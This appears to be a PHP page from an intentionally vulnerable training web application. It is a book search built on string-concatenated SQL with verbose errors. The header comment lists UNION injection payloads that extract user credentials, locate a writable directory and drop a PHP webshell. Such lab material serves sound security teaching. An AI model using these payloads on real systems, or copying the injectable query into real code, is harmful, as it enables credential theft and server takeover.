<?php
// =====================================================================
//  ATTACK 1 (part B) — VULNERABLE PRODUCT SEARCH
//  The search term is concatenated into a SELECT that returns 3 columns
//  (id, title, price) from the books table. This is the clean
//  UNION-injection vector used to:
//    * extract credentials:   ' UNION SELECT id, CONCAT(username,0x3a,password), role FROM users -- -
//    * find the writable dir: ' UNION SELECT 1, @@secure_file_priv, 3 -- -
//    * drop a webshell:        ' UNION SELECT '<'+'?php system($_GET[0]); ...','','' INTO OUTFILE '<dumpdir>/shell.php' -- -
//      (the real payload + exact path are in ATTACK_FLOW.md; a literal
//       PHP close tag is avoided here so it does not end this comment)
//
//  Uses mysqli_query() (single statement) so UNION / INTO OUTFILE work,
//  but stacked queries do not.
// =====================================================================
require __DIR__ . '/../includes/db.php';      // DB first: a DB outage dies cleanly,
require __DIR__ . '/../includes/header.php';  // before any page HTML is emitted.

$q = $_GET['q'] ?? '';
$query = '';
$rows = [];
$err = '';
if ($q !== '') {
    // --- THE VULNERABILITY: string-concatenated SQL ---
    // (table/columns rethemed products->books; the concatenation flaw is
    //  unchanged, and the query still returns exactly 3 columns so every
    //  documented UNION payload works verbatim.)
    $query = "SELECT id, title, price FROM books WHERE title LIKE '%$q%'";
    $res = mysqli_query($mysqli, $query);
    if ($res === false) {
        $err = mysqli_error($mysqli);       // verbose errors on purpose
    } else {
        while ($r = mysqli_fetch_row($res)) { $rows[] = $r; }
    }
}
?>
<h1>Product Search <span class="warn">(vulnerable)</span></h1>
<div class="card">
  <form method="get">
    <label>Search books</label>
    <input name="q" value="<?php echo htmlspecialchars($q); ?>" size="50" autofocus>
    <button type="submit">Search</button>
  </form>
  <?php if ($query): ?><p>Executed query:<br><code><?php echo htmlspecialchars($query); ?></code></p><?php endif; ?>
  <?php if ($err): ?><p class="warn">SQL error: <?php echo htmlspecialchars($err); ?></p><?php endif; ?>
  <?php if ($rows): ?>
    <table>
      <tr><th>col1</th><th>col2</th><th>col3</th></tr>
      <?php foreach ($rows as $r): ?>
        <tr><?php foreach ($r as $c): ?><td><?php echo htmlspecialchars((string)$c); ?></td><?php endforeach; ?></tr>
      <?php endforeach; ?>
    </table>
  <?php elseif ($q !== '' && !$err): ?>
    <p>No results.</p>
  <?php endif; ?>
</div>
<?php require __DIR__ . '/../includes/footer.php'; ?>
